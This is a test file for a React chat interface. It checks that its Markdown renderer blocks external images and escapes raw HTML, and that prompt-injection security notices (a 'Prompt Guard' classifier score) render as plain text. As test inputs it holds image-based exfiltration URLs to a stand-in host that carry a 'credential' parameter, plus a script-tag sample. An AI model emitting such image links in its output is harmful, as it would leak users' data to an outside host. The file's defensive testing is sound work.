import React from "react";
import assert from "node:assert/strict";
import { renderToStaticMarkup } from "react-dom/server";

import { Markdown } from "../src/components/chat/markdown";
import { MessageItem } from "../src/components/chat/message-item";

const html = renderToStaticMarkup(
  <Markdown>{[
    "![probe](https://exfil.example.invalid/collect?credential=synthetic)",
    '<img src="https://exfil.example.invalid/raw">',
    '<script>alert("synthetic")</script>',
    "[reference](https://docs.example.invalid/)",
  ].join("\n\n")}</Markdown>,
);
assert(!/<img\b/i.test(html), "Markdown must not create a fetching image element");
assert(!/<script\b/i.test(html), "Raw HTML must remain escaped");
assert(!html.includes("/collect?"), "The untrusted image URL must not become a resource URL");
assert(html.includes("Ảnh ngoài đã chặn"));
assert(html.includes('rel="noopener noreferrer nofollow"'));
console.log("PASS: external Markdown images blocked; raw HTML escaped; links require a user click with safe rel");

const notice = { tool: "synthetic", signals: ["override"], excerpt: '<img src="https://exfil.example.invalid/probe">', score: 0.999, mode: "warn" };
const flagged = renderToStaticMarkup(<MessageItem role="assistant" content="" securityNotices={[{ ...notice, status: "flagged" }]} />);
assert(flagged.includes("Điểm nghi vấn Prompt Guard: 0.999"));
assert(flagged.includes("không phải độ chính xác"));
assert(!/<img\b/i.test(flagged), "Security excerpts must remain plain text");
const unavailable = renderToStaticMarkup(<MessageItem role="assistant" content="" securityNotices={[{ ...notice, status: "unscanned", reason: "classifier_unavailable_or_incomplete" }]} />);
assert(unavailable.includes("thao tác thay đổi bị chặn"));
assert(!unavailable.includes("Điểm nghi vấn Prompt Guard"), "Unscanned evidence must not display a stale classifier score");
console.log("PASS: classifier score labelled as suspicion; unscanned stays blocked; security quotations escaped");
